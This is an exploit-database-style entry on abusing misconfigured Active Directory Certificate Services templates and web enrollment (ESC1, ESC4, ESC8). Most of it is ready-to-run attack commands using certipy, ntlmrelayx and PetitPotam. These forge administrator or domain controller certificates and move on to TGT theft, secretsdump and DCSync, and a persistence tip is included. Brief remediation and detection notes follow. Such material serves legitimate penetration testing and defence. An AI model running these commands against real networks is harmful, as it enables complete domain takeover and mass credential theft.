---
title: AD CS Certificate Abuse (ESC1 / ESC8, etc.)
cve: No single CVE (Certified Pre-Owned)
severity: critical
cvss: 8.8
product: Active Directory Certificate Services
versions: Any AD CS deployment (misconfiguration)
ports: 80, 443, 135, 445
keywords: adcs, esc1, esc8, certipy, pki, certificate-template
verified: false
sources: Compiled from public material (business logic / implementation / misconfiguration class, no CVE; see references at end)
---

## Fingerprinting

- `[!] Vulnerabilities` appears in the output of `certipy find -u user@domain -p pass -dc-ip DC`.
- `http://<CA>/certsrv/` is reachable (relay target for ESC8).

## Prerequisites

- A domain account (ESC1 only requires the ability to request certificates); ESC8 requires the ability to trigger machine account authentication (PrinterBug/PetitPotam).
- The CA has templates that allow "enrollee supplies subject" or "any purpose".

## PoC

```bash
# 1) Enumerate
certipy find -u user@corp.local -p 'Passw0rd' -dc-ip 10.0.0.10 -vulnerable -stdout

# 2) ESC1: request an admin certificate using a template with controllable subject
certipy req -u user@corp.local -p 'Passw0rd' -ca CORP-CA -template VulnTemplate -upn administrator@corp.local

# 3) Exchange the certificate for a TGT
certipy auth -pfx administrator.pfx -dc-ip 10.0.0.10
```

## Exploitation Steps

1. Use `certipy find` to find ESC1 (`EnrolleeSuppliesSubject`), ESC8 (`Web Enrollment` + NTLM), ESC3 (enrollment agent), ESC4 (writable template ACL).
2. ESC1: request a certificate with `-upn administrator@domain` → `certipy auth` to get a TGT → `secretsdump -k`.
3. ESC8: `ntlmrelayx.py -t http://CA/certsrv/certfnsh.asp -smb2support --adcs --template DomainController` + `PetitPotam.py CA$@DC`, relay the machine account to obtain a DC certificate → `certipy auth -pfx dc.pfx` → DCSync.
4. ESC4: when the template ACL is writable, first modify the template into ESC1 form, then exploit as in step 2.
5. Persistence note: certificate validity is typically 1 year, and the revocation list (CRL) is not necessarily checked — this is why certificates are more stable than tickets, and also the thing most easily missed during cleanup.

## Remediation and Mitigation

- Remove `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` from templates; restrict who can enroll/write the template ACL; enable EPA on the CA and disable NTLM on Web Enrollment.
- Detection: tools like `certipy` leave event 4886/4887 and anomalous `Request ID` entries on the CA.

## References

- SpecterOps "Certified Pre-Owned"; certipy documentation.
